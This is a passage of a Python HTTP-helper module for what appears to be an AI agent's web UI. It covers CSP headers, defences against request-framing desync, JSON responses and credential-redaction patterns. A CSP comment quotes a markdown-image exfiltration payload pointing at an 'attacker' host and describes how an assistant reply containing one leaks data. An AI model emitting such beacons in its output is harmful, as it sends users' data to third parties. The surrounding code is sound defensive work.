"""
Hermes Web UI -- HTTP helper functions.
"""
import base64 as _base64
import binascii as _binascii
import errno
import functools
import json as _json
import logging
import os
import re as _re
import ssl
import sys
import threading
from pathlib import Path
from types import MappingProxyType
from api.config import IMAGE_EXTS, MD_EXTS

logger = logging.getLogger(__name__)

_PUBLIC_MESSAGE_INTERNAL_FIELDS = frozenset({
    "api_content",
    "_row_id",
    "_state_db_row_id",
    "_db_row_id",
    "state_db_row_id",
    "_active_turn_token",
    "_active_turn_user",
    "_fork_child_turn",
    "_pending_journal_recovery",
    "_journal_retry_stream_id",
    "_journal_retry_attempts",
    "_journal_retry_first_seen_ts",
    "_journal_retry_kind",
    "_journal_retry_owner_token",
    "_journal_retry_process_token",
    "_webui_trusted_agent_input_text",
    "_webui_unmatched_native_image_mirror",
})


# Storage full (#9167): a write that hits ENOSPC/EDQUOT is not an internal bug, and the
# user can fix it by freeing space. Report it instead of the generic 500.
_STORAGE_FULL_ERRNOS = frozenset(
    code for code in (errno.ENOSPC, getattr(errno, "EDQUOT", None)) if code is not None)
STORAGE_FULL_MESSAGE = "Storage on the server is full. Free up space and try again."


def is_storage_full(exc: BaseException | None) -> bool:
    """True when ``exc`` or an exception it was raised from is ENOSPC/EDQUOT."""
    seen: set[int] = set()
    while exc is not None and id(exc) not in seen:
        seen.add(id(exc))
        if isinstance(exc, OSError) and exc.errno in _STORAGE_FULL_ERRNOS:
            return True
        exc = exc.__cause__ or exc.__context__
    return False


def send_server_error(handler, exc: BaseException | None) -> None:
    """The last-resort error response: 507 for storage full, generic 500 otherwise."""
    if is_storage_full(exc):
        j(handler, {'error': STORAGE_FULL_MESSAGE}, status=507)
    else:
        j(handler, {'error': 'Internal server error'}, status=500)


# Treat stalled/closed HTTP clients as normal disconnects.  Long-lived SSE
# connections often end this way when a browser tab sleeps, a phone switches
# networks, or Tailscale leaves the socket half-closed.
_CLIENT_DISCONNECT_ERRORS = (
    BrokenPipeError,
    ConnectionResetError,
    ConnectionAbortedError,
    TimeoutError,
    ssl.SSLError,
)


# A peer that vanishes at the *network* layer (a phone that left the LAN, a
# Tailscale peer that dropped, an ARP entry that went stale) surfaces on the
# next write as a bare OSError carrying a routing errno — most commonly
# EHOSTUNREACH ("No route to host"). Those are not BrokenPipe/Reset, so they
# escape _CLIENT_DISCONNECT_ERRORS and every long-lived SSE strand ends as a
# 500 + traceback instead of a clean disconnect.
#
# OSError itself stays OUT of the tuple on purpose (too broad — it also covers
# ENOSPC and file errors, see TestClientDisconnectErrorsTuple), so the
# narrowing lives here, by errno, and is applied by the SSE write helpers.
_CLIENT_DISCONNECT_ERRNOS = frozenset({
    errno.EPIPE,
    errno.ECONNRESET,
    errno.ECONNABORTED,
    errno.EHOSTUNREACH,
    errno.ENETUNREACH,
    errno.ENETDOWN,
    errno.EHOSTDOWN,
    errno.ENOTCONN,
    errno.ECONNREFUSED,
    errno.ETIMEDOUT,
})


def _is_client_disconnect_error(exc: BaseException) -> bool:
    """True when `exc` means "the client is gone", not "the server is broken".

    Narrow by design: the explicit tuple first, then an errno check for the
    bare-OSError routing failures the tuple deliberately excludes. Anything
    else (ENOSPC, EACCES, file errors) returns False and still propagates.
    """
    if isinstance(exc, _CLIENT_DISCONNECT_ERRORS):
        return True
    return isinstance(exc, OSError) and exc.errno in _CLIENT_DISCONNECT_ERRNOS


def _as_client_disconnect(exc: OSError) -> ConnectionResetError:
    """Rebrand a routing-errno OSError as ConnectionResetError.

    The SSE loops in api/routes.py already read `except
    _CLIENT_DISCONNECT_ERRORS:`, so converting once here fixes every one of
    them without touching their catches.
    """
    return ConnectionResetError(exc.errno, exc.strerror or 'client disconnected')


def require(body: dict, *fields) -> None:
    """Phase D: Validate required fields. Raises ValueError with clean message."""
    missing = [f for f in fields if not body.get(f) and body.get(f) != 0]
    if missing:
        raise ValueError(f"Missing required field(s): {', '.join(missing)}")


def bad(handler, msg, status: int=400):
    """Return a clean JSON error response."""
    return j(handler, {'error': msg}, status=status)


def _sanitize_error(e: Exception) -> str:
    """Strip filesystem paths from exception messages before returning to client."""
    import re
    msg = str(e)
    # Remove absolute paths (Unix and Windows)
    msg = re.sub(r'(?:(?:/[a-zA-Z0-9_.-]+)+|(?:[A-Z]:\\[^\s]+))', '<path>', msg)
    return msg


def safe_resolve(root: Path, requested: str) -> Path:
    """Resolve a relative path inside root, raising ValueError on traversal."""
    resolved = (root / requested).resolve()
    resolved.relative_to(root.resolve())  # raises ValueError if outside root
    return resolved


def split_media_token_ref(text: str, match) -> tuple[str, str] | None:
    """Split a MEDIA regex match into its clean ref and detached prose suffix."""
    ref = str(match.group(1) or "")
    suffix = ""
    before = str(text or "")[: match.start()]
    for value, forms in (
        ('"', ('"', "&quot;")),
        ("'", ("'", "&#39;")),
    ):
        if not any(before.endswith(form) for form in forms):
            continue
        close_form = ""
        close_at = -1
        for form in forms:
            index = ref.rfind(form)
            if index > close_at:
                close_form = form
                close_at = index
        if close_at <= 0:
            continue
        after_quote = ref[close_at + len(close_form) :]
        if not _re.fullmatch(r"[.,;:!?]*", after_quote):
            continue
        ref = ref[:close_at]
        suffix = value + after_quote
        break
    punctuation_start = len(ref)
    while punctuation_start and ref[punctuation_start - 1] in ".,;:!?":
        punctuation_start -= 1
    trailing_punctuation = ref[punctuation_start:]
    for delimiter in ("***", "___", "**", "__", "*", "_", "`"):
        if not before.endswith(delimiter):
            continue
        opener_start = len(before) - len(delimiter)
        if opener_start > 0 and before[opener_start - 1] == delimiter[0]:
            continue
        candidate = ref
        after_delimiter = ""
        if trailing_punctuation and candidate[: -len(trailing_punctuation)].endswith(delimiter):
            candidate = candidate[: -len(trailing_punctuation)]
            after_delimiter = trailing_punctuation
        if candidate == delimiter:
            return None
        if candidate.endswith(delimiter) and len(candidate) > len(delimiter):
            closer_start = len(candidate) - len(delimiter)
            if candidate[closer_start - 1] == delimiter[0]:
                continue
            ref = candidate[: -len(delimiter)]
            # The matching closer proves only its own bytes are outside the
            # reference. Punctuation immediately before it may be a legal
            # filename or URL byte and must remain bound to the ref.
            suffix = delimiter + after_delimiter + suffix
            break
    # A bare trailing punctuation byte is ambiguous: it may be prose, but it
    # may also be part of a real local filename or remote URL. Only the quote
    # and delimiter branches above have evidence from a matching opener that a
    # closer is outside the MEDIA ref, so preserve every other byte verbatim.
    if not ref:
        return None
    return ref, suffix


_CSP_CONNECT_BASE = (
    "'self' http://127.0.0.1:* http://localhost:* http://ipc.localhost "
    "https://127.0.0.1:* https://localhost:* "
    "ws://127.0.0.1:* ws://localhost:*"
)
_CSP_EXTRA_CONNECT_RE = _re.compile(
    r"^(?:https?|wss?)://(?:\*\.)?[A-Za-z0-9._~-]+(?::(?P<port>\d{1,5}|\*))?$"
)
# Validator for an opt-in frame-src allowlist entry (HERMES_WEBUI_CSP_FRAME_EXTRA).
# Only http(s) origins (optional wildcard subdomain + optional port) are accepted —
# the same shape as the connect-extra validator minus the ws/wss schemes, since an
# iframe src is always http(s).
_CSP_EXTRA_FRAME_RE = _re.compile(
    r"^https?://(?:\*\.)?[A-Za-z0-9._~-]+(?::(?P<port>\d{1,5}|\*))?$"
)
# Validator for an opt-in img-src allowlist entry (HERMES_WEBUI_CSP_IMG_EXTRA).
# Accepts the same http(s) origin shape as the frame-extra validator, PLUS the
# bare scheme tokens `https:` and `http:` as an explicit opt-out escape hatch
# for operators who deliberately want to restore wide remote-image loading.
_CSP_EXTRA_IMG_RE = _re.compile(
    r"^(?:https?:|https?://(?:\*\.)?[A-Za-z0-9._~-]+(?::(?:\d{1,5}|\*))?)$"
)
_CSP_HEADER_NAME = 'Content-Security-Policy'
_CSP_SHARED_POLICY_TEMPLATE = (
    "default-src 'self' https://*.cloudflareaccess.com; "
    "object-src 'none'; "
    "frame-ancestors 'none'; "
    "script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net https://static.cloudflareinsights.com blob:; "
    "worker-src blob: 'self' https://cdn.jsdelivr.net; "
    "style-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net https://fonts.googleapis.com; "
    "img-src {img_src}; "
    "font-src 'self' data: https://fonts.gstatic.com; "
    "media-src 'self' data: blob:; "
    "connect-src {connect_src}; "
    "frame-src {frame_src}; "
    "manifest-src 'self' https://*.cloudflareaccess.com; "
    "base-uri 'self'; form-action 'self'"
)
# Base img-src: same-origin files, inline data: URIs (how the renderer embeds
# generated/pasted images), and blob: — but NOT bare `https:`. A remote
# `![alt](https://attacker/?data=…)` in an assistant reply renders as a live
# <img> and the browser beacons to that origin on render with no tool call or
# approval — the markdown-image exfiltration class (EchoLeak, #7941). The WebUI
# loads no remote images of its own (CDN assets are scripts/styles, governed by
# script-src/style-src), so default-deny here only blocks the exfil vector.
# Operators who need remote images can allowlist specific hosts (or re-add the
# bare `https:` scheme) via HERMES_WEBUI_CSP_IMG_EXTRA.
_CSP_IMG_BASE = "'self' data: blob:"
# Base frame-src: same-origin only by default (so the existing same-origin
# dashboard/extension iframes keep working). An operator can widen it, opt-in,
# via HERMES_WEBUI_CSP_FRAME_EXTRA — e.g. to embed a self-hosted dashboard in an
# extension tab. This governs what THIS page may embed; it does NOT affect
# frame-ancestors (who may embed the WebUI), which stays 'none'.
_CSP_FRAME_BASE = "'self'"


def _valid_csp_extra_connect_source(source: str) -> bool:
    match = _CSP_EXTRA_CONNECT_RE.fullmatch(source)
    if not match:
        return False
    port = match.group("port")
    if not port or port == "*":
        return True
    try:
        return 1 <= int(port) <= 65535
    except ValueError:
        return False


def _csp_extra_connect_src() -> str:
    raw = os.getenv("HERMES_WEBUI_CSP_CONNECT_EXTRA", "").strip()
    if not raw:
        return ""
    sources = raw.split()
    if not sources or any(not _valid_csp_extra_connect_source(src) for src in sources):
        logger.warning("Ignoring invalid HERMES_WEBUI_CSP_CONNECT_EXTRA value")
        return ""
    return " " + " ".join(sources)


def _valid_csp_extra_frame_source(source: str) -> bool:
    match = _CSP_EXTRA_FRAME_RE.fullmatch(source)
    if not match:
        return False
    port = match.group("port")
    if not port or port == "*":
        return True
    try:
        return 1 <= int(port) <= 65535
    except ValueError:
        return False


def _csp_extra_frame_src() -> str:
    raw = os.getenv("HERMES_WEBUI_CSP_FRAME_EXTRA", "").strip()
    if not raw:
        return ""
    sources = raw.split()
    if not sources or any(not _valid_csp_extra_frame_source(src) for src in sources):
        logger.warning("Ignoring invalid HERMES_WEBUI_CSP_FRAME_EXTRA value")
        return ""
    return " " + " ".join(sources)


def _valid_csp_extra_img_source(source: str) -> bool:
    # Bare scheme tokens are an explicit opt-out escape hatch (restore wide
    # remote images). The regex already validates port range via \d{1,5}, but
    # re-check it here for the origin form to reject e.g. :99999.
    if source in ("https:", "http:"):
        return True
    match = _CSP_EXTRA_IMG_RE.fullmatch(source)
    if not match:
        return False
    # Extract a trailing :port (not the scheme colon) and range-check it.
    tail = source.rsplit(":", 1)[-1]
    if tail.isdigit():
        try:
            return 1 <= int(tail) <= 65535
        except ValueError:
            return False
    return True


def _csp_extra_img_src() -> str:
    raw = os.getenv("HERMES_WEBUI_CSP_IMG_EXTRA", "").strip()
    if not raw:
        return ""
    sources = raw.split()
    if not sources or any(not _valid_csp_extra_img_source(src) for src in sources):
        logger.warning("Ignoring invalid HERMES_WEBUI_CSP_IMG_EXTRA value")
        return ""
    return " " + " ".join(sources)


def csp_img_extra_sources(extra_img_src: str | None = None) -> list[str]:
    """Validated HERMES_WEBUI_CSP_IMG_EXTRA entries as a list, for the page config.

    The renderer mirrors this list so a remote image outside the allowlist is
    shown as an inert click-to-open link rather than a blocked <img>. Pass the
    value already computed for the response's CSP header so the page and the
    header always agree; ``None`` reads (and validates) the environment.
    """
    value = _csp_extra_img_src() if extra_img_src is None else extra_img_src
    return value.split()


def _csp_connect_src(extra_connect_src: str = "") -> str:
    return f"{_CSP_CONNECT_BASE} https://cdn.jsdelivr.net{extra_connect_src}"


def _csp_frame_src(extra_frame_src: str = "") -> str:
    return f"{_CSP_FRAME_BASE}{extra_frame_src}"


def _csp_img_src(extra_img_src: str = "") -> str:
    return f"{_CSP_IMG_BASE}{extra_img_src}"


def _build_csp_enforced_policy(
    extra_connect_src: str | None = None,
    extra_frame_src: str | None = None,
    extra_img_src: str | None = None,
) -> str:
    if extra_connect_src is None:
        extra_connect_src = _csp_extra_connect_src()
    if extra_frame_src is None:
        extra_frame_src = _csp_extra_frame_src()
    if extra_img_src is None:
        extra_img_src = _csp_extra_img_src()
    return _CSP_SHARED_POLICY_TEMPLATE.format(
        connect_src=_csp_connect_src(extra_connect_src),
        frame_src=_csp_frame_src(extra_frame_src),
        img_src=_csp_img_src(extra_img_src),
    )


def _build_csp_report_only_policy(
    extra_connect_src: str | None = None,
    extra_frame_src: str | None = None,
    extra_img_src: str | None = None,
) -> str:
    return (
        _build_csp_enforced_policy(extra_connect_src, extra_frame_src, extra_img_src)
        + "; report-uri /api/csp-report; report-to csp-endpoint"
    )


def _security_headers(handler):
    """Add security headers to every response."""
    extra_connect_src = _csp_extra_connect_src()
    extra_frame_src = _csp_extra_frame_src()
    # A route that already embedded the image allowlist in its body (the app
    # shell's window.__HERMES_CONFIG__.imgSrcExtra) pre-sets this attribute so
    # the header and the page agree for this response; otherwise read it here.
    # Consume it: with keep-alive one handler instance serves several requests,
    # and a later response on the same connection must read its own value.
    preset_img_src = getattr(handler, "_csp_extra_img_src_preset", None)
    if preset_img_src is not None:
        try:
            delattr(handler, "_csp_extra_img_src_preset")
        except AttributeError:
            pass
    extra_img_src = preset_img_src if isinstance(preset_img_src, str) else _csp_extra_img_src()
    handler._csp_extra_connect_src = extra_connect_src
    handler._csp_extra_frame_src = extra_frame_src
    handler._csp_extra_img_src = extra_img_src
    handler.send_header('X-Content-Type-Options', 'nosniff')
    handler.send_header('X-Frame-Options', 'DENY')
    handler.send_header('Referrer-Policy', 'same-origin')
    handler.send_header(_CSP_HEADER_NAME, _build_csp_enforced_policy(extra_connect_src, extra_frame_src, extra_img_src))
    handler.send_header(
        'Permissions-Policy',
        'camera=(), microphone=(self), geolocation=(), clipboard-write=(self)'
    )


def arm_connection_close(handler) -> None:
    """Mark the connection dead BEFORE a reject-before-read response is written.

    A rejection that answers without consuming the request body leaves those
    bytes queued in ``rfile``; reusing the connection makes the next HTTP/1.1
    request parse mid-body (the classic ``{}GET ... -> 501``). Arming must
    happen before the response is flushed so ``advertise_connection_close()``
    can serialize it into the response headers.

    Best-effort: handler stubs and read-only doubles may reject the attribute,
    and a failure here must never turn a 4xx into a 500.
    """
    try:
        handler.close_connection = True
    except Exception:
        pass


# What ``unsupported_transfer_encoding()`` reports for a header that declares no
# coding at all (``Transfer-Encoding:``). A placeholder rather than the raw '' so
# the return value is never a falsy non-``None`` — callers test ``is not None``,
# and an empty string would also render as a hole in the rejection message.
_BLANK_TRANSFER_CODING = '(blank)'

# The only whitespace a field value may be padded with: RFC 9110 OWS is SP/HTAB
# and nothing else. ``str.strip()`` would also erase U+00A0 and U+0085 -- both
# reachable over the wire, because request lines decode as latin-1 -- and
# ``Content-Length: \xa00`` would then read back as a genuine ``0`` while its
# payload sat unread on the socket. Padding a value with a character the grammar
# does not allow makes it unreadable, not zero.
_FIELD_VALUE_OWS = ' \t'


def _framing_header_values(handler, name: str) -> list[str]:
    """Every value the wire carried for one framing header, tolerating stubs.

    ALL values, not just the first: ``Message.get()`` returns only the first
    occurrence, so a request carrying ``Content-Length: 0`` followed by
    ``Content-Length: 42`` reads back as length zero. Its 42 body bytes are then
    never consumed and get parsed as the next request line -- the same poisoning
    this module exists to prevent, reached by duplicating a header rather than by
    omitting one. Conflicting framing is only visible if every value is.

    A real handler carries an ``email.message.Message`` (case-insensitive
    ``get_all()``, like the wire); the suite's ``SimpleNamespace(headers={...})``
    doubles are plain dicts, which are not, so fall back to a case-insensitive
    scan for those. A missing or odd ``headers`` must never raise: every caller
    is on a rejection path where an exception becomes a spurious 500.
    """
    headers = getattr(handler, 'headers', None)
    if headers is None:
        return []
    try:
        get_all = getattr(headers, 'get_all', None)
        if callable(get_all):
            values = get_all(name)
            return [] if values is None else [str(v) for v in values if v is not None]
        if isinstance(headers, dict):
            lowered = name.lower()
            return [
                str(v) for k, v in headers.items()
                if str(k).lower() == lowered and v is not None
            ]
        value = headers.get(name)
        return [] if value is None else [str(value)]
    except Exception:
        return []


def _declared_content_lengths(handler) -> set[int] | None:
    """Distinct declared ``Content-Length`` values, or ``None`` if any is unreadable.

    ``None`` means the framing cannot be trusted at all (a value that will not
    parse); an empty set means no length was declared.

    A BLANK or whitespace-only value is unreadable, NOT absent. ``Content-Length:``
    with payload bytes behind it declares a body whose size the header refuses to
    state; skipping the empty value reported "no length declared", so the
    rejection kept the connection alive and those bytes were parsed as the next
    request line (403 then ``400 Bad request syntax ('{...}GET /api/... HTTP/1.1')``).
    Absence is something only the wire can say, and ``_framing_header_values()``
    already reports a header the request never carried as no value at all -- so
    anything that *is* here and does not parse has to be treated as pending bytes,
    exactly like ``banana`` or two lengths that disagree. Note ``Message`` collapses
    ``Content-Length:`` and ``Content-Length:   `` to the same ``''``.

    "Parses" means RFC 9110's ``Content-Length = 1*DIGIT``: an unsigned run of
    ASCII digits, nothing else. ``int()`` is far more generous than the grammar --
    it accepts a leading sign, PEP 515 underscores and non-ASCII digits -- and
    every such spelling of ZERO used to read back as an honest ``0`` and take the
    keep-alive branch below with its payload still queued: ``Content-Length: +0``
    (also ``-0``, ``0_0``, ``+00``, ``\\xa00``) answered 403 with no
    ``Connection: close``, then ``400 Bad request syntax ('{...}GET /api/...')``
    -- the same trace as a blank value. A sign is only invisible on a NON-zero
    value, where the wrong parse happens to close anyway. Anything the grammar
    rejects is unreadable framing, which means a body may be pending.

    The ``int()`` guard stays even though ``isdigit()`` has already vetted every
    character: a digit run longer than ``sys.get_int_max_str_digits()`` (4300)
    raises ``ValueError`` too, and this runs on rejection paths where an
    exception becomes a spurious 500.
    """
    parsed: set[int] = set()
    for raw in _framing_header_values(handler, 'Content-Length'):
        # RFC 9110 §5.3: a list-valued field may arrive as repeated lines OR as
        # one comma-combined line, and the two spellings mean the same thing.
        # So "0, 0" is the same bodyless request as two "Content-Length: 0"
        # headers and must keep its keep-alive; only a DISAGREEING list (caught
        # below by len(parsed) > 1) is unframeable. Without the split the comma
        # fails isdigit() and every agreeing list over-closed a healthy socket.
        for member in raw.split(','):
            stripped = member.strip(_FIELD_VALUE_OWS)
            if not (stripped.isascii() and stripped.isdigit()):
                return None
            try:
                parsed.add(int(stripped))
            except ValueError:
                return None
    return parsed


def unreadable_content_length(handler) -> bool:
    """True when ``Content-Length`` cannot be trusted to frame the body.

    Either a value that will not parse (``banana``, ``0x5``, or a BLANK one), or
    two or more values that disagree. None of them can tell a reader how many
    bytes to drain, so such a request can only be rejected -- with the connection
    armed for close, since bytes may still be queued behind it.
    """
    parsed = _declared_content_lengths(handler)
    return parsed is None or len(parsed) > 1


def request_declares_body(handler) -> bool:
    """True when the request's framing declares a body that is still queued.

    Keyed on the wire, not on the method: ``Transfer-Encoding`` present (chunked
    framing hides the length until the terminating chunk is read) or
    ``Content-Length`` present and non-zero. The method proves nothing in either
    direction -- a GET may carry a declared body and a POST/PUT/DELETE may carry
    none -- and a static per-method flag therefore both misses body-bearing
    "read" requests (whose unread bytes poison the next pooled request) and
    kills healthy keep-alive on body-less writes.

    A blank, unparseable or self-contradicting ``Content-Length`` counts as a
    declared body, as does ANY ``Transfer-Encoding`` -- ``identity`` and a blank
    value included: a value we cannot interpret does not prove the body's absence,
    and the safe assumption for connection reuse is that bytes are pending. Only
    framing that positively says "no body" -- no framing header at all, or every
    declared length agreeing on zero -- keeps the connection alive.
    """
    if unsupported_transfer_encoding(handler) is not None:
        return True
    parsed = _declared_content_lengths(handler)
    if parsed is None:
        return True
    return any(length != 0 for length in parsed)


def unsupported_transfer_encoding(handler) -> str | None:
    """Return the transfer coding this server cannot decode, or ``None``.

    EVERY present value counts, with no exemption for any coding.
    ``BaseHTTPRequestHandler`` decodes none of them: it hands every reader a raw
    ``rfile``, so a chunked body reads back as its literal chunk framing while a
    ``Content-Length``-based reader sees length 0 and consumes nothing at all.
    RFC 9112 section 6.3 says the same thing normatively -- a request whose final
    transfer coding is not ``chunked`` has a body length the recipient cannot
    determine, so it must be refused and the connection closed. Such a request
    can therefore only be rejected, and only with the connection armed for close,
    because its payload bytes are still queued on the socket.

    ``identity`` used to be exempt as a coding that "frames nothing". It is not:
    it names no framing either, and RFC 7230 removed it from the transfer codings
    altogether. A sidecar rejection then answered 403 with keep-alive and the
    payload was parsed as the next request line
    (``400 Bad request syntax ('{...}GET /api/health/agent HTTP/1.1')``), and all
    four upload handlers fell through to a length-0 read, answered 400 "No file
    field in request" and left the multipart bytes on the socket
    (``400 Bad request syntax ('--x')``). Nothing legitimate is lost: no client
    sends a transfer coding this server could have honoured.

    A header present but EMPTY (``Transfer-Encoding:``) is reported through
    ``_BLANK_TRANSFER_CODING`` rather than as ``''``, so callers testing
    ``is not None`` and the 411 message both read right. Only an ABSENT header
    yields no values at all -- absence is something only the wire can say.

    The first value is enough precisely because no value is acceptable; it is
    reported as-is (SP/HTAB trimmed, the one padding RFC 9110 allows) purely so
    the rejection message names what arrived.
    """
    values = _framing_header_values(handler, 'Transfer-Encoding')
    if not values:
        return None
    return values[0].strip(_FIELD_VALUE_OWS) or _BLANK_TRANSFER_CODING


def arm_connection_close_if_body_pending(handler) -> bool:
    """Arm close for a reject-before-read, but only if a body was really declared.

    Returns whether the connection was armed. Use this instead of
    ``arm_connection_close()`` wherever the rejection can also fire on a request
    with no body: closing then would drop a pooled client's healthy connection
    for no framing reason.
    """
    if not request_declares_body(handler):
        return False
    arm_connection_close(handler)
    return True


def advertise_connection_close(handler) -> None:
    """Serialize ``close_connection`` into exactly one ``Connection: close`` header.

    ``BaseHTTPRequestHandler`` tracks ``close_connection`` internally but never
    writes it to the wire, so a server-side close is invisible to the client: a
    pooled client reuses the socket and fails with BrokenPipeError instead of
    opening a fresh connection. Call this from ``end_headers()``, before the
    header buffer is flushed.

    Dedup is derived from the pending header buffer rather than a private flag,
    because the SSE endpoints send their own ``Connection: close`` (and
    ``send_header`` itself flips ``close_connection`` when they do) — keying off
    a flag we set ourselves would emit the header twice on every stream.

    Both attribute reads are defensive: partially-built handler stubs in the
    test suite carry neither ``close_connection`` nor ``_headers_buffer``, and
    header emission must not depend on their presence. The buffer is also
    type-checked before it is scanned -- a stub whose ``_headers_buffer`` is a
    truthy non-iterable (a bare ``Mock``) would otherwise raise ``TypeError``
    from inside ``end_headers()``, which ``_handle_write`` would swallow into a
    spurious 500.
    """
    if not getattr(handler, 'close_connection', False):
        return
    buffered = getattr(handler, '_headers_buffer', None)
    for raw in buffered if isinstance(buffered, (list, tuple)) else ():
        if raw[:11].lower() == b'connection:':
            return
    handler.send_header('Connection', 'close')


def flush_pending_auth_cookies(handler) -> None:
    pending = getattr(handler, '_pending_set_cookies', None)
    if not pending:
        return
    handler._pending_set_cookies = []
    for cookie in pending:
        handler.send_header('Set-Cookie', cookie)


def _accepts_gzip(handler) -> bool:
    """Check if the client accepts gzip encoding."""
    headers = getattr(handler, 'headers', None)
    if not headers:
        return False
    ae = headers.get('Accept-Encoding', '')
    return 'gzip' in ae


def _safe_write(handler, body: bytes) -> None:
    """Write response body, ignoring expected client disconnect errors.

    Logs disconnects at debug level so they are observable without
    polluting stdout/stderr during normal operation (SSE reconnects,
    tab closes, mobile network switches, etc.).
    """
    try:
        handler.end_headers()
        handler.wfile.write(body)
    except _CLIENT_DISCONNECT_ERRORS as exc:
        import logging
        logging.getLogger("hermes.webui").debug(
            "Client disconnected mid-response (%s): %s",
            type(exc).__name__,
            getattr(handler, "path", "?"),
        )


def _json_response_body(payload, *, pretty: bool = True) -> bytes:
    """Serialize API JSON responses.

    Sidebar/session endpoints can return thousands of rows on large installs.
    Pretty-printing large list responses inflates both CPU and wire bytes. Keep
    the public helper default stable for existing tests/callers; hot paths can
    opt into compact JSON with ``pretty=False``.
    """
    formatting = {'indent': 2} if pretty else {'separators': (',', ':')}
    body = _json.dumps(payload, ensure_ascii=False, **formatting)
    try:
        return body.encode('utf-8')
    except UnicodeEncodeError:
        # Recovery preserves provider surrogate halves losslessly. Keep the
        # same payload/format while making its JSON safe for UTF-8 transport.
        return _json.dumps(payload, ensure_ascii=True, **formatting).encode('utf-8')


def j(handler, payload, status: int=200, extra_headers: dict=None, *, pretty: bool = True) -> None:
    """Send a JSON response.

    *extra_headers*: optional dict of additional headers to include
    (e.g., {'Set-Cookie': '...'}).  Headers are sent before end_headers().
    """
    body = _json_response_body(payload, pretty=pretty)
    handler.send_response(status)
    handler.send_header('Content-Type', 'application/json; charset=utf-8')

    # Gzip-compress responses over 1KB when the client accepts it.
    # Typical JSON API responses compress 70-80%, giving a big speedup
    # for large payloads (session history, message lists).
    if _accepts_gzip(handler) and len(body) > 1024:
        import gzip
        body = gzip.compress(body, compresslevel=4)
        handler.send_header('Content-Encoding', 'gzip')

    handler.send_header('Content-Length', str(len(body)))
    handler.send_header('Cache-Control', 'no-store')
    _security_headers(handler)
    flush_pending_auth_cookies(handler)
    if extra_headers:
        for k, v in extra_headers.items():
            handler.send_header(k, v)
    _safe_write(handler, body)


def t(
    handler,
    payload,
    status: int=200,
    content_type: str='text/plain; charset=utf-8',
    extra_headers: dict=None,
) -> None:
    """Send a plain text or HTML response."""
    body = payload if isinstance(payload, bytes) else str(payload).encode('utf-8')
    handler.send_response(status)
    handler.send_header('Content-Type', content_type)
    handler.send_header('Content-Length', str(len(body)))
    handler.send_header('Cache-Control', 'no-store')
    _security_headers(handler)
    if extra_headers:
        for k, v in extra_headers.items():
            handler.send_header(k, v)
    flush_pending_auth_cookies(handler)
    _safe_write(handler, body)


MAX_BODY_BYTES = 20 * 1024 * 1024  # 20MB limit for non-upload POST bodies


# ── Credential redaction ──────────────────────────────────────────────────────

# hermes-agent's redaction policy is not fixed at import time:
# ``agent.redact.register_redaction_patterns()`` (reached from plugins through
# ``PluginContext.register_redaction_patterns``) rebuilds the prefix matcher by
# REBINDING two module globals that ``redact_sensitive_text`` reads on every
# call: ``_PREFIX_RE`` (the compiled alternation) and ``_PREFIX_SUBSTRINGS``
# (its pre-screen). Every registry shape since the registry appeared swaps both
# (``_rebuild_prefix_matcher``); the registry dict/list itself is never read on
# the redaction path. Agents that predate the registry never rebind them, and
# without hermes-agent there is no policy at all. The identities of these two
# objects are therefore a complete, O(1) fingerprint of the runtime-mutable
# part of the policy the small-string memo depends on (#8844).
_REDACTION_POLICY_KEYS = ("_PREFIX_RE", "_PREFIX_SUBSTRINGS")
_NO_REDACTION_POLICY = MappingProxyType({})
_REDACTION_POLICY_MISSING = object()  # tells an absent policy name from an empty one (#8847)


def _redaction_policy_namespace(redact_sensitive_text, module):
    """Return the globals ``redact_sensitive_text`` resolves its policy from.

    Prefers the function's own ``__globals__`` (exactly what it reads at call
    time, even if ``sys.modules`` later points elsewhere), then the module
    dict. A namespace with neither policy key (old agent, stub, wrapper) maps
    to an immutable empty mapping: a constant fingerprint, i.e. today's
    never-invalidated memo.
    """
    for ns in (getattr(redact_sensitive_text, "__globals__", None), getattr(module, "__dict__", None)):
        if isinstance(ns, dict) and any(key in ns for key in _REDACTION_POLICY_KEYS):
            return ns
    return _NO_REDACTION_POLICY


# A private-key block runs from a BEGIN line to the first END line after it;
# the empty group marks that the END line was reached. The second branch
# matters only when a BEGIN line has no END after it: then no later BEGIN line
# has one either, so it takes the rest of the text in one step and the text is
# kept. With the first branch alone, a search retried every later BEGIN line
# and scanned to the end of the text from each one (quadratic in the number
# of unterminated BEGIN lines).
_PRIVATE_KEY_BLOCK_RE = _re.compile(
    r"-----BEGIN[A-Z ]*PRIVATE KEY-----(?:[\s\S]*?-----END[A-Z ]*PRIVATE KEY-----()|[\s\S]*)"
)


def _private_key_block_replacement(match) -> str:
    return "[REDACTED PRIVATE KEY]" if match.group(1) is not None else match.group(0)


def _redact_private_key_blocks(text: str) -> str:
    return _PRIVATE_KEY_BLOCK_RE.sub(_private_key_block_replacement, text)


def _build_redact_fn():
    """Return a redactor backed by hermes-agent plus local fallback patterns."""
    # Fallback mirrors the agent's known credential prefixes so WebUI API
    # responses remain a hard redaction boundary even without hermes-agent.
    # Keep this active even when hermes-agent is importable so API responses do
    # not regress if the agent redactor misses a token shape.
    _CRED_RE = _re.compile(
        r"(?<![A-Za-z0-9_-])("
        r"sk-[A-Za-z0-9_-]{10,}"          # OpenAI / Anthropic / OpenRouter
        r"|ghp_[A-Za-z0-9]{10,}"          # GitHub PAT (classic)
        r"|github_pat_[A-Za-z0-9_]{10,}"  # GitHub PAT (fine-grained)
        r"|gho_[A-Za-z0-9]{10,}"          # GitHub OAuth token
        r"|ghu_[A-Za-z0-9]{10,}"          # GitHub user-to-server token
        r"|ghs_[A-Za-z0-9]{10,}"          # GitHub server-to-server token
        r"|ghr_[A-Za-z0-9]{10,}"          # GitHub refresh token
        r"|xox[baprs]-[A-Za-z0-9-]{10,}"  # Slack tokens
        r"|AIza[A-Za-z0-9_-]{30,}"        # Google API keys
        r"|pplx-[A-Za-z0-9]{10,}"         # Perplexity
        r"|fal_[A-Za-z0-9_-]{10,}"        # Fal.ai
        r"|fc-[A-Za-z0-9]{10,}"           # Firecrawl
        r"|bb_live_[A-Za-z0-9_-]{10,}"    # BrowserBase
        r"|gAAAA[A-Za-z0-9_=-]{20,}"      # Codex encrypted tokens
        r"|AKIA[A-Z0-9]{16}"              # AWS Access Key ID
        r"|sk_live_[A-Za-z0-9]{10,}"      # Stripe secret key (live)
        r"|sk_test_[A-Za-z0-9]{10,}"      # Stripe secret key (test)
        r"|rk_live_[A-Za-z0-9]{10,}"      # Stripe restricted key
